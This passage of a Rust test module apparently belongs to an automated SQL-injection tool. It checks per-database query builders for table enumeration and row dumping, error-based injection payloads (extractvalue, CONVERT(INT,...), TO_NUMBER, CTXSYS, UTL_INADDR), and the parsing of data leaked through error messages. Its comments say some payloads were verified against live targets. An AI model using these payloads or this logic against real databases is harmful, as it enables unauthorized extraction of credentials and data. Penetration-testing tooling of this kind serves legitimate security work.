        let dump = d.dump_row_at("public", "users", &["id".into(), "name".into()], 0);
        assert!(dump.contains("COALESCE(CAST(\"id\" AS text),'NULL')"));
        assert!(dump.contains("||'~|~'||"));
        assert!(dump.contains("FROM \"public\".\"users\""));
    }

    #[test]
    fn mssql_pagination_and_dump() {
        let d = Dialect::for_dbms(Dbms::MsSql);
        let t = d.table_at("dbo", 3);
        assert!(t.contains("OFFSET 3 ROWS FETCH NEXT 1 ROWS ONLY"));
        // MSSQL filters interpolate as CHAR()+CHAR()+... ('d','b','o'), not
        // a bare 0x... hex literal (see `string_literal`'s doc comment for
        // why that silently matches nothing against information_schema).
        assert!(t.contains("table_schema=CHAR(100)+CHAR(98)+CHAR(111)"));
        let dump = d.dump_row_at("dbo", "users", &["id".into()], 0);
        assert!(dump.contains("COALESCE(CAST([id] AS varchar(max)),'NULL')"));
        assert!(dump.contains("FROM [dbo].[users]"));
    }

    #[test]
    fn oracle_pagination_uses_row_number() {
        let d = Dialect::for_dbms(Dbms::Oracle);
        let t = d.table_at("HR", 2);
        assert!(t.contains("ROW_NUMBER() OVER (ORDER BY table_name)"));
        assert!(t.contains("WHERE rn=3"));
        assert!(t.contains("FROM all_tables WHERE owner='HR'"));
        assert!(d.users_count().contains("all_users"));
    }

    #[test]
    fn sqlite_uses_pragma_and_single_db() {
        let d = Dialect::for_dbms(Dbms::Sqlite);
        assert_eq!(d.users_count(), "(SELECT 0)");
        assert!(d.tables_count("main").contains("sqlite_master"));
        assert!(d
            .columns_count("main", "users")
            .contains("pragma_table_info('users')"));
        assert!(d.column_at("main", "users", 0).contains("name||' '||type"));
        // No schema qualification for SQLite.
        assert_eq!(d.qualified("main", "users"), "\"users\"");
        let dump = d.dump_row_at("main", "users", &["id".into()], 1);
        assert!(dump.contains("LIMIT 1 OFFSET 1"));
        assert!(dump.contains("FROM \"users\""));
    }

    #[test]
    fn error_payloads_per_dbms() {
        // MySQL keeps the XPATH/double-query pack.
        let my = Dialect::for_dbms(Dbms::MySql).error_payloads("version()");
        assert!(my.iter().any(|p| p.contains("extractvalue")));
        // PostgreSQL forces a text→int cast wrapped in the error mark.
        let pg = Dialect::for_dbms(Dbms::PostgreSql).error_payloads("version()");
        assert!(pg
            .iter()
            .any(|p| p.contains("CAST(('qQsRmP'||(version())::text||'qQsRmP') AS INT)")));
        // MSSQL uses CONVERT(INT, ...).
        let ms = Dialect::for_dbms(Dbms::MsSql).error_payloads("@@version");
        assert!(ms
            .iter()
            .any(|p| p.contains("CONVERT(INT,('qQsRmP'+CAST((@@version)")));
        // Oracle: TO_NUMBER (no special grants, tried first — verified live)
        // plus CTXSYS/UTL_INADDR as privilege-gated fallbacks.
        let or = Dialect::for_dbms(Dbms::Oracle).error_payloads("user");
        assert_eq!(or[0], " AND 1=TO_NUMBER('qQsRmP'||(user)||'qQsRmP')");
        assert!(or.iter().any(|p| p.contains("CTXSYS.DRITHSX.SN")));
        assert!(or.iter().any(|p| p.contains("UTL_INADDR")));
        // MySQL wraps with hex 0x7e; the others with the literal error mark.
        assert!(my.iter().all(|s| s.contains("0x7e")));
        for p in [&pg, &ms, &or] {
            assert!(p.iter().all(|s| s.contains("qQsRmP")));
        }
        // SQLite has no error-based channel.
        assert!(Dialect::for_dbms(Dbms::Sqlite)
            .error_payloads("x")
            .is_empty());
    }

    #[test]
    fn parse_error_value_mysql_single_tilde() {
        let my = Dialect::for_dbms(Dbms::MySql);
        let body = "XPATH syntax error: '~8.0.35'";
        assert_eq!(my.parse_error_value(body), Some("8.0.35".into()));

        // A real MySQL 8.0 XPATH error for a CONCAT_WS(0x7e7c7e,...) dump
        // row: the value itself contains `~` (the ROW_SEP), which must not
        // be mistaken for the closing delimiter (found against a live
        // MySQL target — the single leading `~` is ours, the closing `'` is
        // MySQL's own, so `~` must not be a terminator here).
        let row_body = "XPATH syntax error: '~1~|~alice~|~s3cr3t_alice' in /app.php:12";
        assert_eq!(
            my.parse_error_value(row_body),
            Some("1~|~alice~|~s3cr3t_alice".into())
        );
    }

    #[test]
    fn parse_error_value_marked_dbms() {
        // PostgreSQL/MSSQL/Oracle wrap with the literal error mark on both
        // ends, so the close is simply its next occurrence — regardless of
        // what quote character that back-end's own error text uses, and
        // safe even if the engine's own boilerplate contains a stray `~`
        // (Oracle's ORA-01722 quotes the offending character generically).
        let pg = Dialect::for_dbms(Dbms::PostgreSql);
        let body = "invalid input syntax: unable to convert '~' here: \"qQsRmP5.7.42qQsRmP\"";
        assert_eq!(pg.parse_error_value(body), Some("5.7.42".into()));

        // Still correct when the value itself contains `~` (a dump row).
        let row_body = "invalid input syntax: \"qQsRmP1~|~alice~|~bobqQsRmP\"";
        assert_eq!(
            pg.parse_error_value(row_body),
            Some("1~|~alice~|~bob".into())
        );
    }

    #[test]
    fn split_row_handles_nulls_and_width() {
        let v = split_row("1~|~alice~|~NULL", 3);
        assert_eq!(v, vec![Some("1".into()), Some("alice".into()), None]);
        // Under-wide rows are padded.
        assert_eq!(
            split_row("x", 2),
            vec![Some("x".into()), Some(String::new())]
        );
    }

    #[test]
    fn as_scalar_wraps_select_only() {
        let d = Dialect::for_dbms(Dbms::MySql);
        assert_eq!(d.as_scalar("SELECT 1;"), "(SELECT 1)");
        assert_eq!(d.as_scalar("@@version"), "@@version");
    }
}
